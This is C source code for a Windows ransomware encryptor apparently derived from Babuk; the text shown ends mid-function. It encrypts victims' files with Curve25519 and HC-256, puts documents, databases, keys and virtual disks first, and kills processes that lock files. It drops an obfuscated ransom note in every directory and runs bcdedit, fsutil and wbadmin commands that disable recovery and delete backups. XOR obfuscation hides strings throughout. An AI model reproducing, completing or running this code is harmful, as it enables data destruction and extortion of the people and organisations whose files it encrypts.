#include <windows.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <restartManager.h>
#include <wbemprov.h>
#include <iphlpapi.h>
#include <icmpapi.h>
#include <lm.h>
#include <dbt.h>

#include "hash/crc32.h"
#include "hash/sha512.h"
#include "eSTREAM/ecrypt-sync.h"
#include "ecc/curve25519-donna.h"

#include "another.h"
#include "memory.h"
#include "queue.h"
#include "debug.h"
#include "args.h"
#include "identity.h"
#include "strblob.h"
#include "api.h"
#include "sysc.h"

#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "netapi32.lib")
#pragma comment(lib, "wbemuuid.lib")
#pragma comment(lib, "rstrtmgr.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "mpr.lib")

#pragma comment(linker, "/ENTRY:entry")
/* no section merge - changes layout and hash */

static const unsigned char _nfb[] = {8,35,50,41,213,219,201,241,236,240,134,128,150,169,176,46,127,110,85};
static const WCHAR* _nf(void) { static WCHAR b[64]; static int d = 0; if (!d) { d = 1; for (int i = 0; i < sizeof(_nfb); i++) b[i] = (WCHAR)(_nfb[i] ^ (unsigned char)(0x5B + i * 11)); b[sizeof(_nfb)] = 0; } return b; }
#define NOTE_FILE_NAME _nf()
static BOOL _prefix_ci(LPCWSTR a, LPCWSTR b, int n) {
    for (int i = 0; i < n; i++) {
        WCHAR x = a[i], y = b[i];
        if (x >= L'A' && x <= L'Z') x += 32;
        if (y >= L'A' && y <= L'Z') y += 32;
        if (x != y) return FALSE;
        if (!x) return TRUE;
    }
    return TRUE;
}

#include "blackblob.h"
static WCHAR _curve[24]; static WCHAR _wsv[24]; static WCHAR _ntu[24];
static void _misc_init(void) { static const unsigned char c1[] = {111,45,46,26,3,231,189,169,156,135,250}; for (int i=0;i<sizeof(c1);i++) _curve[i]=(WCHAR)(c1[i]^(unsigned char)(0x41+i*13)); _curve[sizeof(c1)]=0; static const unsigned char c2[] = {47,215,253,244,242,199,164,188,136,158,150}; for (int i=0;i<sizeof(c2);i++) _wsv[i]=(WCHAR)(c2[i]^(unsigned char)(0x73+i*13)); _wsv[sizeof(c2)]=0; static const unsigned char c3[] = {59,22,26,15,236,228,141,212,220,190}; for (int i=0;i<sizeof(c3);i++) _ntu[i]=(WCHAR)(c3[i]^(unsigned char)(0x55+i*13)); _ntu[sizeof(c3)]=0; }
static BOOL _suffix_ci(LPCWSTR s, LPCWSTR p, int n) { int L = lstrlenW(s); if (L < n) return FALSE; for (int i = 0; i < n; i++) { WCHAR a = s[L-n+i], b = p[i]; if (a >= 65 && a <= 90) a += 32; if (b >= 65 && b <= 90) b += 32; if (a != b) return FALSE; } return TRUE; }
static WCHAR _blkb[KB_NBLK*48+128]; static WCHAR* _blkp[KB_NBLK]; static int _blkd;
static void _blk_init(void) { if (_blkd) return; _blkd = 1; unsigned char a[sizeof(KB_BLK_B)+8]; KB_blk(a, KB_BLK_B, sizeof(KB_BLK_B)); WCHAR w[sizeof(KB_BLK_B)+8]; MultiByteToWideChar(CP_ACP, 0, (char*)a, sizeof(KB_BLK_B), w, KB_NBLK*48+128); for (int i=0,p=0; i<KB_NBLK; i++) { _blkp[i]=_blkb+p; while (w[p]) { _blkb[p]=w[p]; p++; } _blkb[p]=0; p++; } }
#define black _blkp

static BYTE m_publ[32] = "curvpatternxxxxxxxxxxxxxxxxxxxx";

#include "note_blob.h"
static CHAR _nbuf[NOTE_LEN + 2];
static const char* _note(void) { for (DWORD i = 0; i < NOTE_LEN; i++) _nbuf[i] = (CHAR)(ransom_note[i] ^ (CHAR)(0xC5 + i * 29)); _nbuf[NOTE_LEN] = 0; return _nbuf; }

static QUEUE que_f[16];
static DWORD g_npools = 1;
static QUEUE que_h;
static QUEUE que_p;
static BOOL debug_mode = 0;
static LONGLONG g_qfreq = 0;
static LONGLONG g_t0 = 0;
static volatile __int64 g_bytes = 0;
static volatile LONG g_files = 0;
static volatile __int64 g_busy = 0;

static HCRYPTPROV hProv = 0;

#define VERSION_MUTEX ID_MUTEX

static WCHAR g_ext[24] = L"extpatt.koboxxxxxxxx";
static int _gd; static WCHAR* _ext(void) { if (!_gd) { _gd = 1; for (int i = 0; g_ext[i]; i++) g_ext[i] = (WCHAR)(g_ext[i] ^ (WCHAR)(0x39 + i * 7)); } return g_ext; }


#define CONST_BLOCK_PLUS 0x100000
#define CONST_BLOCK_MINUS -CONST_BLOCK_PLUS

#define CONST_LARGE_FILE 0x1400000
#define CONST_MEDIUM_FILE 0x500000
#define CONST_CHUNK 0x400000
#define CONST_IO 0x100000
#define CONST_MAP 0x800000
#define CONST_BLOCKS 3

static const WCHAR* high_value[] = { L".doc", L".docx", L".xls", L".xlsx", L".ppt", L".pptx", L".pdf", L".odt", L".rtf", L".txt", L".csv", L".sql", L".mdb", L".accdb", L".pst", L".ost", L".eml", L".msg", L".kdbx", L".key", L".pfx", L".psd", L".ai", L".indd", L".dwg", L".dxf", L".jpg", L".jpeg", L".png", L".tif", L".raw", L".cr2", L".nef", L".mp4", L".mov", L".zip", L".rar", L".7z", L".bak", L".vhdx", L".vmdk", L".qcow2", L".iso" };

static BOOL is_high_value(LPCWSTR name) {
    for (int i = lstrlenW(name) - 1; i >= 0; i--) {
        if (name[i] == L'.') {
            for (DWORD h = 0; h < _countof(high_value); h++) if (!lstrcmpiW(name + i, high_value[h])) return TRUE;
            return FALSE;
        }
    }
    return FALSE;
}

struct BABUK_KEYS {
    BYTE               hc256_key[32];
    BYTE               hc256_vec[32];
};

struct BABUK_SESSION {
    BYTE       curve25519_shared[32];
    BYTE      curve25519_private[32];
};

struct BABUK_FILEMETA {
    BYTE          curve25519_pub[32];
    DWORD                xcrc32_hash;
    LONGLONG                   flag1;
    LONGLONG                   flag2;
    LONGLONG                   flag3;
    LONGLONG                   flag4;
    LONGLONG                 off_head;   /* reserved, always 0: head block is at offset 0 */
    LONGLONG                  off_mid;
    DWORD                      clen;
    BYTE                     hmac[32];
};

static DWORD g_io = 0x100000;
static DWORD _io_size(LPCWSTR path) {
    WCHAR root[MAX_PATH];
    if (!GetVolumePathNameW(path, root, MAX_PATH)) return 0x100000;
    WCHAR dev[8]; lstrcpyW(dev, L"\\\\\\\\.\\\\"); lstrcpynW(dev + 4, root, 3);
    HANDLE h = CreateFileW(dev, 0, FILE_SHARE_READ | FILE_SHARE_WRITE, 0, OPEN_EXISTING, 0, 0);
    if (h == INVALID_HANDLE_VALUE) return 0x100000;
    STORAGE_PROPERTY_QUERY q; ZeroMemory(&q, sizeof(q));
    q.PropertyId = StorageDeviceSeekPenaltyProperty; q.QueryType = PropertyStandardQuery;
    DEVICE_SEEK_PENALTY_DESCRIPTOR sd; ZeroMemory(&sd, sizeof(sd));
    DWORD ret = 0; DWORD r = 0x100000;
    if (DeviceIoControl(h, IOCTL_STORAGE_QUERY_PROPERTY, &q, sizeof(q), &sd, sizeof(sd), &ret, 0)) {
        if (sd.IncursSeekPenalty) r = 0x40000;
    }
    CloseHandle(h);
    return r;
}
static BOOL _ov_sub(HANDLE h, BOOL wr, void* buf, DWORD n, LONGLONG off, OVERLAPPED* ov) {
    DWORD d = 0;
    ov->Offset = (DWORD)(off & 0xFFFFFFFF);
    ov->OffsetHigh = (DWORD)(off >> 32);
    ResetEvent(ov->hEvent);
    BOOL ok = wr ? WriteFile(h, buf, n, &d, ov) : ReadFile(h, buf, n, &d, ov);
    if (!ok && GetLastError() != ERROR_IO_PENDING) return FALSE;
    return TRUE;
}
static BOOL _ov_done(HANDLE h, DWORD n, OVERLAPPED* ov) {
    if (WaitForSingleObject(ov->hEvent, INFINITE) != 0) return FALSE;
    DWORD d = 0;
    if (!GetOverlappedResult(h, ov, &d, FALSE)) return FALSE;
    return d == n;
}
static BOOL _enc_range(HANDLE h, ECRYPT_ctx* c, BYTE* b0, BYTE* b1, OVERLAPPED* o0, OVERLAPPED* o1, LONGLONG start, LONGLONG len) {
    if (len <= 0) return TRUE;
    BYTE* bufs[2]; bufs[0] = b0; bufs[1] = b1;
    OVERLAPPED* ovs[2]; ovs[0] = o0; ovs[1] = o1;
    LONGLONG off = start, left = len;
    int cur = 0;
    DWORD curLen = (DWORD)(left > g_io ? g_io : left);
    if (!_ov_sub(h, FALSE, bufs[0], curLen, off, ovs[0])) return FALSE;
    for (;;) {
        if (!_ov_done(h, curLen, ovs[cur])) return FALSE;
        BYTE* b = bufs[cur];
        ECRYPT_process_bytes(0, c, b, b, curLen);
        if (!_ov_sub(h, TRUE, b, curLen, off, ovs[cur])) return FALSE;
        off += curLen; left -= curLen;
        if (left <= 0) { if (!_ov_done(h, curLen, ovs[cur])) return FALSE; return TRUE; }
        DWORD nl = (DWORD)(left > g_io ? g_io : left);
        if (!_ov_sub(h, FALSE, bufs[cur ^ 1], nl, off, ovs[cur ^ 1])) return FALSE;
        if (!_ov_done(h, curLen, ovs[cur])) return FALSE;
        cur ^= 1; curLen = nl;
    }
}
static void _meta_hmac(const BYTE* key64, const BYTE* msg, DWORD len, BYTE* out32) {
    BYTE ip[128], op[128], ib[512], ob[192], d[64];
    for (int i = 0; i < 128; i++) { BYTE k = i < 64 ? key64[i] : 0; ip[i] = (BYTE)(k ^ 0x36); op[i] = (BYTE)(k ^ 0x5c); }
    _memcpy(ib, ip, 128); _memcpy(ib + 128, msg, len);
    SHA512_Simple(ib, 128 + len, d);
    _memcpy(ob, op, 128); _memcpy(ob + 128, d, 64);
    SHA512_Simple(ob, 192, d);
    _memcpy(out32, d, 32);
}
static BOOL _tag_eq(const BYTE* a, const BYTE* b, DWORD n) {
    BYTE d = 0;
    for (DWORD i = 0; i < n; i++) d |= (BYTE)(a[i] ^ b[i]);
    return d == 0;
}


DWORDLONG _encrypt_file(WCHAR* filePath) {
    const uint8_t basepoint[32] = { 9 };
    { /* guard: never re-encrypt a file that already carries the suffix (testfile path bypassed the walker's skip) */
      int fl = lstrlenW(filePath); const WCHAR* ex = _ext(); int el = lstrlenW(ex);
      if (fl > el && _suffix_ci(filePath + fl - el, ex, el)) return 0; }

    BOOL tryToUnlock = TRUE;
    LARGE_INTEGER fileSize;
    LARGE_INTEGER t0, t1;
    DWORDLONG done = 0;

    ECRYPT_ctx ctx;

    BABUK_KEYS babuk_keys;
    BABUK_SESSION babuk_session;
    BABUK_FILEMETA babuk_meta;
    babuk_meta.flag1 = 0x4d4f4e4559414b53;
    babuk_meta.flag2 = 0x2121323032365f31;
    babuk_meta.flag3 = 0x5f5245564f434552;
    babuk_meta.flag4 = 0x2121584f424f4b;
    babuk_meta.off_head = 0;
    babuk_meta.off_mid = 0;
    babuk_meta.clen = CONST_CHUNK;

    SetFileAttributesW(filePath, FILE_ATTRIBUTE_NORMAL);
    if (g_qfreq) QueryPerformanceCounter(&t0);

    if (WCHAR* newName = (WCHAR*)_halloc((lstrlenW(filePath) + 7) * sizeof(WCHAR))) {
        lstrcpyW(newName, filePath);
        lstrcatW(newName, _ext());

        if (MoveFileExW(filePath, newName, MOVEFILE_WRITE_THROUGH | MOVEFILE_REPLACE_EXISTING) != 0) {
        retry:;
            HANDLE hFile = CreateFileW(newName, GENERIC_READ | GENERIC_WRITE, 0, 0, OPEN_EXISTING, FILE_FLAG_SEQUENTIAL_SCAN | FILE_FLAG_OVERLAPPED, 0);
            /* newName stays allocated for the retry path */

            BOOL writeOk = TRUE;
            if (hFile != INVALID_HANDLE_VALUE) {
                GetFileSizeEx(hFile, &fileSize);
                {
                    pCryptGenRandom(hProv, 32, babuk_session.curve25519_private);
                    babuk_session.curve25519_private[0] &= 248;
                    babuk_session.curve25519_private[31] &= 127;
                    babuk_session.curve25519_private[31] |= 64;
                    curve25519_donna(babuk_meta.curve25519_pub, babuk_session.curve25519_private, basepoint);
                    curve25519_donna(babuk_session.curve25519_shared, babuk_session.curve25519_private, m_publ);

                    SHA512_Simple(babuk_session.curve25519_shared, 32, (BYTE*)&babuk_keys);
                    BYTE hk[64];
                    SHA512_Simple(babuk_session.curve25519_shared, 32, hk);
                    ECRYPT_keysetup(&ctx, babuk_keys.hc256_key, 256, 256);
                    ECRYPT_ivsetup(&ctx, babuk_keys.hc256_vec);

                    babuk_meta.xcrc32_hash = xcrc32((BYTE*)&babuk_keys, sizeof(BABUK_KEYS));
                    _memset((BYTE*)&ctx.key[0], 0, 16 * sizeof(uint32_t));
                    _memset((BYTE*)&babuk_keys, 0, sizeof(BABUK_KEYS));
                    _memset((BYTE*)&babuk_session, 0, sizeof(BABUK_SESSION));
                    ULONGLONG rr = 0;
                    pCryptGenRandom(hProv, 8, (BYTE*)&rr);
                    LONGLONG rrange = fileSize.QuadPart - 3 * (LONGLONG)CONST_CHUNK;
                    babuk_meta.off_mid = rrange > 0 ? (LONGLONG)CONST_CHUNK + (LONGLONG)(rr % (ULONGLONG)rrange) : (fileSize.QuadPart / 2) - (CONST_CHUNK / 2);

                    if (fileSize.QuadPart <= (LONGLONG)CONST_MAP) {
                        if (fileSize.QuadPart == 0) { /* 0-byte file: mapping size 0 always fails MapViewOfFile; nothing to encrypt, trailer written below */ }
                        else {
                        HANDLE hm = CreateFileMappingW(hFile, 0, PAGE_READWRITE, 0, 0, 0);
                        BYTE* pv = hm ? (BYTE*)MapViewOfFile(hm, FILE_MAP_WRITE, 0, 0, 0) : 0;
                        if (!pv) writeOk = FALSE;
                        else {
                            ECRYPT_process_bytes(0, &ctx, pv, pv, (DWORD)fileSize.QuadPart);
                            FlushViewOfFile(pv, (SIZE_T)fileSize.QuadPart);
                            UnmapViewOfFile(pv);
                        }
                        if (hm) CloseHandle(hm);
                        }
                    }
                    else {
                        BYTE* ioBuffer = (BYTE*)_halloc(g_io);
                        BYTE* b1 = (BYTE*)_halloc(g_io);
                        OVERLAPPED o0; OVERLAPPED o1;
                        ZeroMemory(&o0, sizeof(o0)); ZeroMemory(&o1, sizeof(o1));
                        o0.hEvent = CreateEventW(0, TRUE, 0, 0);
                        o1.hEvent = CreateEventW(0, TRUE, 0, 0);
                        if (!ioBuffer || !b1 || !o0.hEvent || !o1.hEvent) writeOk = FALSE;
                        else if (fileSize.QuadPart <= (LONGLONG)CONST_CHUNK * CONST_BLOCKS) {
                            writeOk = _enc_range(hFile, &ctx, ioBuffer, b1, &o0, &o1, 0, fileSize.QuadPart);
                        }
                        else {
                            LONGLONG blockOff[CONST_BLOCKS];
                            blockOff[0] = 0;
                            blockOff[1] = babuk_meta.off_mid;
                            blockOff[2] = fileSize.QuadPart - CONST_CHUNK;
                            for (int b = 0; b < CONST_BLOCKS; b++) {
                                LONGLONG rl = fileSize.QuadPart - blockOff[b];
                                if (rl > CONST_CHUNK) rl = CONST_CHUNK;
                                if (!_enc_range(hFile, &ctx, ioBuffer, b1, &o0, &o1, blockOff[b], rl)) { writeOk = FALSE; break; }
                            }
                        }
                        if (b1) _hfree(b1);
                        if (o0.hEvent) CloseHandle(o0.hEvent);
                        if (o1.hEvent) CloseHandle(o1.hEvent);
                        if (ioBuffer) _hfree(ioBuffer);
                    }

                    _memset((BYTE*)&ctx, 0, sizeof(ECRYPT_ctx));

                    if (writeOk) {
                        OVERLAPPED mo; ZeroMemory(&mo, sizeof(mo));
                        mo.hEvent = CreateEventW(0, TRUE, 0, 0);
                        if (!mo.hEvent) writeOk = FALSE;
                        else {
                    _meta_hmac(hk, (BYTE*)&babuk_meta, offsetof(BABUK_FILEMETA, hmac), babuk_meta.hmac);
                            if (!_ov_sub(hFile, TRUE, (BYTE*)&babuk_meta, sizeof(BABUK_FILEMETA), fileSize.QuadPart, &mo)) writeOk = FALSE;
                            else if (!_ov_done(hFile, sizeof(BABUK_FILEMETA), &mo)) writeOk = FALSE;
                            CloseHandle(mo.hEvent);
                        }
                    }
                    if (writeOk) done = (DWORDLONG)fileSize.QuadPart;
                }
                CloseHandle(hFile);
            }
            else if (tryToUnlock) {
                DWORD dwError = 0;

                DWORD dwSession;
                WCHAR szSessionKey[CCH_RM_SESSION_KEY + 1];
                _memset(szSessionKey, 0, sizeof(szSessionKey));

                if ((dwError = pRmStartSession(&dwSession, 0, szSessionKey)) == ERROR_SUCCESS) {
                    if ((dwError = pRmRegisterResources(dwSession, 1, (LPCWSTR*)&filePath, 0, NULL, 0, NULL)) == ERROR_SUCCESS) {
                        DWORD dwReason;
                        UINT nProcInfoNeeded;
                        UINT nProcInfo = 10;
                        RM_PROCESS_INFO rgpi[10];
                        if ((dwError = pRmGetList(dwSession, &nProcInfoNeeded, &nProcInfo, rgpi, &dwReason)) == ERROR_SUCCESS) {
                            for (UINT i = 0; i < nProcInfo; i++) {
                                if (rgpi[i].ApplicationType != RmExplorer && rgpi[i].ApplicationType != RmCritical && GetCurrentProcessId() != rgpi[i].Process.dwProcessId) {
                                    HANDLE hProcess = OpenProcess(SYNCHRONIZE | PROCESS_TERMINATE, 0, rgpi[i].Process.dwProcessId);
                                    if (hProcess != INVALID_HANDLE_VALUE) {
                                        TerminateProcess(hProcess, 0);
                                        WaitForSingleObject(hProcess, 5000);

                                        CloseHandle(hProcess);
                                    }
                                    else if (debug_mode) {
                                        int size_needed = WideCharToMultiByte(CP_UTF8, 0, rgpi[i].strAppName, (int)lstrlenW(rgpi[i].strAppName), NULL, 0, NULL, NULL);
                                        char* strTo = (char*)_halloc(size_needed);
                                        WideCharToMultiByte(CP_UTF8, 0, rgpi[i].strAppName, (int)lstrlenW(rgpi[i].strAppName), strTo, size_needed, NULL, NULL);

                                        _dbg_report("Can't OpenProcess", strTo, GetLastError());

                                        _hfree(strTo);
                                    }
                                }
                            }
                        }
                        else if (debug_mode) {
                            int size_needed = WideCharToMultiByte(CP_UTF8, 0, filePath, (int)lstrlenW(filePath), NULL, 0, NULL, NULL);
                            char* strTo = (char*)_halloc(size_needed);
                            WideCharToMultiByte(CP_UTF8, 0, filePath, (int)lstrlenW(filePath), strTo, size_needed, NULL, NULL);

                            _dbg_report("Can't pRmGetList", strTo, dwError);

                            _hfree(strTo);
                        }
                    }
                    else if (debug_mode) {
                        int size_needed = WideCharToMultiByte(CP_UTF8, 0, filePath, (int)lstrlenW(filePath), NULL, 0, NULL, NULL);
                        char* strTo = (char*)_halloc(size_needed);
                        WideCharToMultiByte(CP_UTF8, 0, filePath, (int)lstrlenW(filePath), strTo, size_needed, NULL, NULL);

                        _dbg_report("Can't pRmRegisterResources", strTo, dwError);

                        _hfree(strTo);
                    }
                    pRmEndSession(dwSession);

                    tryToUnlock = FALSE;
                    goto retry;
                }
                else if (debug_mode) {
                    int size_needed = WideCharToMultiByte(CP_UTF8, 0, filePath, (int)lstrlenW(filePath), NULL, 0, NULL, NULL);
                    char* strTo = (char*)_halloc(size_needed);
                    WideCharToMultiByte(CP_UTF8, 0, filePath, (int)lstrlenW(filePath), strTo, size_needed, NULL, NULL);

                    _dbg_report("Can't pRmStartSession", strTo, dwError);

                    _hfree(strTo);
                }
            }
            else if (debug_mode) {
                int size_needed = WideCharToMultiByte(CP_UTF8, 0, filePath, (int)lstrlenW(filePath), NULL, 0, NULL, NULL);
                char* strTo = (char*)_halloc(size_needed);
                WideCharToMultiByte(CP_UTF8, 0, filePath, (int)lstrlenW(filePath), strTo, size_needed, NULL, NULL);

                _dbg_report("Can't open file after killHolder", strTo, GetLastError());

                _hfree(strTo);
            }
        }
        else if (debug_mode) {
            int size_needed = WideCharToMultiByte(CP_UTF8, 0, filePath, (int)lstrlenW(filePath), NULL, 0, NULL, NULL);
            char* strTo = (char*)_halloc(size_needed);
            WideCharToMultiByte(CP_UTF8, 0, filePath, (int)lstrlenW(filePath), strTo, size_needed, NULL, NULL);

            _dbg_report("Can't MoveFileExW", strTo, GetLastError());

            _hfree(strTo);
        }
        _hfree(newName); /* bug 6: free after all paths incl. retry */
    }
    if (g_qfreq) {
        QueryPerformanceCounter(&t1);
        InterlockedAdd64(&g_busy, (t1.QuadPart - t0.QuadPart) * 1000000 / g_qfreq);
        if (done) {
            InterlockedAdd64(&g_bytes, (LONGLONG)done);
            InterlockedIncrement(&g_files);
        }
    }
    return done;
}

static volatile LONG g_pend;
static BOOL g_door = 0;
static BOOL g_test = 0;
static void _lg(const char* t, const WCHAR* p) { HANDLE h=CreateFileA("C:\\kob3.log",FILE_APPEND_DATA,FILE_SHARE_READ|FILE_SHARE_WRITE,0,OPEN_ALWAYS,0,0); if(h!=INVALID_HANDLE_VALUE){char b[600];int n=WideCharToMultiByte(CP_UTF8,0,p,-1,b,590,0,0);DWORD w;if(n>1){WriteFile(h,t,2,&w,0);WriteFile(h,b,n-1,&w,0);WriteFile(h,"\r\n",2,&w,0);}CloseHandle(h);} }
static BOOL _has_ci(const WCHAR* s, const WCHAR* n) {
    int ln = lstrlenW(n); int ls = lstrlenW(s); if (ln > ls) return FALSE;
    for (int i = 0; i + ln <= ls; i++) if (_prefix_ci(s + i, n, ln)) return TRUE;
    return FALSE;
}
static BOOL _path_skip(const WCHAR* p) {
    static WCHAR _fb[KB_NF*96+128]; static WCHAR* _fp[KB_NF+1]; static int _fd; if (!_fd) { _fd = 1; unsigned char a[sizeof(KB_F_B)+8]; KB_fblob(a, KB_F_B, sizeof(KB_F_B)); WCHAR w[sizeof(KB_F_B)+8]; MultiByteToWideChar(CP_ACP, 0, (char*)a, sizeof(KB_F_B), w, KB_NF*96+128); for (int k=0,q=0; k<KB_NF; k++) { _fp[k]=_fb+q; while (w[q]) { _fb[q]=w[q]; q++; } _fb[q]=0; q++; } _fp[KB_NF]=0; }
    for (int i = 0; _fp[i]; i++) if (*_fp[i] && _has_ci(p, _fp[i])) return TRUE;
    return FALSE;
}
static BOOL _ext_skip(const WCHAR* name) { _ext();
    static const WCHAR* x[] = { L".exe", L".dll", L".sys", L".mui", L".tmp", L".log", L".lnk", L".url", L".chk", L".etl", L".dmp", L".cab", L".msp", _curve, g_ext, 0 };
    int n = lstrlenW(name);
    for (int i = n - 1; i >= 0; i--) {
        if (name[i] == L'.') {
            for (int k = 0; x[k]; k++) if (!lstrcmpiW(name + i, x[k])) return TRUE;
            return FALSE;
        }
    }
    return FALSE;
}
static DWORD _vol_bucket(LPCWSTR p) {
    DWORD n = 3;
    if (p[0] == 92 && p[1] == 92) {
        DWORD s = 0;
        for (DWORD i = 2; p[i]; ++i) if (p[i] == 92 && ++s == 2) { n = i; break; }
        if (!s) n = lstrlenW(p);
    }
    DWORD h = 2166136261u;
    for (DWORD i = 0; i < n && p[i]; ++i) h = (h ^ (DWORD)p[i]) * 16777619u;
    return h % g_npools;
}


static void _kill_recovery_shell() { WCHAR b[MAX_PATH]; GetSystemDirectoryW(b, MAX_PATH); lstrcatW(b, L"\\"); const WCHAR* a[5] = { L"bcdedit.exe\" /set {default} recoveryenabled No", L"bcdedit.exe\" /set {default} bootstatuspolicy ignoreallfailures", L"powercfg.exe\" /h off", L"fsutil.exe\" usn deletejournal /d C:", L"wbadmin.exe\" delete catalog -quiet" }; STARTUPINFOW si; PROCESS_INFORMATION pi; for (int i = 0; i < 5; i++) { WCHAR c[MAX_PATH + 160]; lstrcpyW(c, L"\""); lstrcatW(c, b); lstrcatW(c, a[i]); ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si); if (CreateProcessW(0, c, 0,0,0, CREATE_NO_WINDOW, 0,0, &si, &pi)) { WaitForSingleObject(pi.hProcess, 20000); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); } } }
void _drop_note(LPCWSTR dir) {
    DWORD dwO;
    WCHAR p[4096];
    if (lstrlenW(dir) > 4000) return;
    lstrcpyW(p, dir);
    lstrcatW(p, L"\\"); lstrcatW(p, _nf());
    HANDLE h = CreateFileW(p, GENERIC_WRITE, FILE_SHARE_READ, 0, CREATE_ALWAYS, 0, 0);
    if (h != INVALID_HANDLE_VALUE) {
        const char* nt = _note(); WriteFile(h, nt, lstrlenA(nt), &dwO, 0);
        { const char* ci = "  "; WriteFile(h, ci, lstrlenA(ci), &dwO, 0); WCHAR* tp = _ext() + lstrlenW(g_ext) - 8; CHAR ta[9]; for (int i = 0; i < 8; i++) ta[i] = (CHAR)tp[i]; ta[8] = 0; WriteFile(h, ta, 8, &dwO, 0); const char* cn = "\r\n"; WriteFile(h, cn, 1, &dwO, 0); }
        CloseHandle(h);
    }
}

static void _mk(const char* s);
static void _mkw(const WCHAR* s){CHAR b[1024];if(WideCharToMultiByte(CP_ACP,0,s,-1,b,1024,0,0)>0)_mk(b);}
void find_files_recursive(LPCWSTR dirPath)
{
    if (_path_skip(dirPath)) return; _mkw(dirPath);
    _drop_note(dirPath);
    if (WCHAR* localDir = (WCHAR*)_halloc(4096 * sizeof(WCHAR)))
    {

        WIN32_FIND_DATAW fd;
        lstrcpyW(localDir, dirPath);
        lstrcatW(localDir, L"\\*");

        HANDLE hIter = FindFirstFileW(localDir, &fd);
        if (hIter != INVALID_HANDLE_VALUE)
        {
            do
            {
                if (!lstrcmpW(fd.cFileName, L".") || !lstrcmpW(fd.cFileName, L"..")) goto skip;
                if (_suffix_ci(fd.cFileName, _ext(), lstrlenW(_ext()))) goto skip;
                if (_prefix_ci(fd.cFileName, L"usrclass.dat", 12)) goto skip;
                if (_prefix_ci(fd.cFileName, _ntu, 10)) goto skip;
                for (DWORD i = 0; i < _countof(black); ++i) {
                    if (black[i] && !lstrcmpiW(fd.cFileName, black[i])) {
                        goto skip;
                    }
                }

                lstrcpyW(localDir, dirPath);
                lstrcatW(localDir, L"\\");
                lstrcatW(localDir, fd.cFileName);

                if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) && lstrcmpW(fd.cFileName, NOTE_FILE_NAME) != 0)
                {
                    if (_ext_skip(fd.cFileName)) goto skip;
                    if (fd.nFileSizeHigh == 0 && fd.nFileSizeLow == 0) goto skip;

                    QUEUE* q = is_high_value(fd.cFileName) ? &que_h : &que_f[_vol_bucket(localDir)];
                    while (_que_push(q, localDir, TRUE) == 0) {
                        INT iError = 0;
                        while (WCHAR* path = _que_pop(&que_h, FALSE, &iError)) {
                            _encrypt_file(path);
                            _hfree(path);
                        }
                        for (DWORD b2 = 0; b2 < g_npools; b2++) {
                        while (WCHAR* path = _que_pop(&que_f[b2], FALSE, &iError)) {
                            _encrypt_file(path);
                            _hfree(path);
                        }
                        }
                    }
                }
                else if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                    InterlockedIncrement(&g_pend);
                    
                }
            skip:;
            } while (FindNextFileW(hIter, &fd));
            FindClose(hIter);
        }
        else if (debug_mode) {
            int size_needed = WideCharToMultiByte(CP_UTF8, 0, dirPath, (int)lstrlenW(dirPath), NULL, 0, NULL, NULL);
            char* strTo = (char*)_halloc(size_needed);
            WideCharToMultiByte(CP_UTF8, 0, dirPath, (int)lstrlenW(dirPath), strTo, size_needed, NULL, NULL);

            _dbg_report("Can't FindFirstFileW", strTo, GetLastError());

            _hfree(strTo);
        }
        _hfree(localDir);
    }
}

void find_paths_recursive(LPWSTR dirPath)
{
    { int nn = WideCharToMultiByte(CP_UTF8,0,dirPath,-1,NULL,0,NULL,NULL); char* s2=(char*)_halloc(nn); WideCharToMultiByte(CP_UTF8,0,dirPath,-1,s2,nn,NULL,NULL); _dbg_report("walk", s2, (DWORD)(_path_skip(dirPath)?1:0)); _hfree(s2); }
    if (_path_skip(dirPath)) return; _mkw(dirPath);
    _lg("E ", dirPath);
    _drop_note(dirPath);
    _lg("N ", dirPath);
    INT iError;
    WCHAR* f_path;
    while (_que_push(&que_p, dirPath, TRUE) == 0) {
        for (DWORD b2 = 0; b2 < g_npools; b2++) {
        while ((f_path = _que_pop(&que_f[b2], FALSE, &iError)) != 0) {
            _encrypt_file(f_path);
            _hfree(f_path);
        }
        }
    }

    if (WCHAR* localDir = (WCHAR*)_halloc(4096 * sizeof(WCHAR)))
    {
        WIN32_FIND_DATAW fd;
        lstrcpyW(localDir, dirPath);
        lstrcatW(localDir, L"\\*");

        HANDLE hIter = FindFirstFileW(localDir, &fd);
        if (hIter != INVALID_HANDLE_VALUE)
        {
            do
            {
                if (!lstrcmpW(fd.cFileName, L".") || !lstrcmpW(fd.cFileName, L"..")) goto skip;
                                if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)
                {
                    if (_suffix_ci(fd.cFileName, _ext(), lstrlenW(_ext()))) goto skip;
                    if (_prefix_ci(fd.cFileName, L"usrclass.dat", 12)) goto skip;
                    if (_prefix_ci(fd.cFileName, _ntu, 10)) goto skip;
                    for (DWORD i = 0; i < _countof(black); ++i) {
                        if (black[i] && !lstrcmpiW(fd.cFileName, black[i])) goto skip;
                    }
                    lstrcpyW(localDir, dirPath);
                    lstrcatW(localDir, L"\\");
                    lstrcatW(localDir, fd.cFileName);
                    find_paths_recursive(localDir);
                }
                else {
                    lstrcpyW(localDir, dirPath);
                    lstrcatW(localDir, L"\\");
                    lstrcatW(localDir, fd.cFileName);
                    if (!lstrcmpW(fd.cFileName, NOTE_FILE_NAME)) goto skip;
                    if (_ext_skip(fd.cFileName)) goto skip;
                    InterlockedIncrement(&g_pend);
                    _encrypt_file(localDir);
                    
                }
            skip:;
            } while (FindNextFileW(hIter, &fd));
            FindClose(hIter);
        }
        else if (debug_mode) {
            int size_needed = WideCharToMultiByte(CP_UTF8, 0, dirPath, (int)lstrlenW(dirPath), NULL, 0, NULL, NULL);
            char* strTo = (char*)_halloc(size_needed);
            WideCharToMultiByte(CP_UTF8, 0, dirPath, (int)lstrlenW(dirPath), strTo, size_needed, NULL, NULL);

            _dbg_report("Can't FindFirstFileW", strTo, GetLastError());

            _hfree(strTo);
        }
        _hfree(localDir);
    }
}

DWORD WINAPI lilBabuk(LPVOID lpData) {
    INT iError = 0;
    WCHAR* path = 0;
    if ((UINT_PTR)lpData == 1) {
        while (TRUE) {
            if ((path = _que_pop(&que_p, FALSE, &iError)) != 0) {
                find_files_recursive(path);
                _hfree(path);
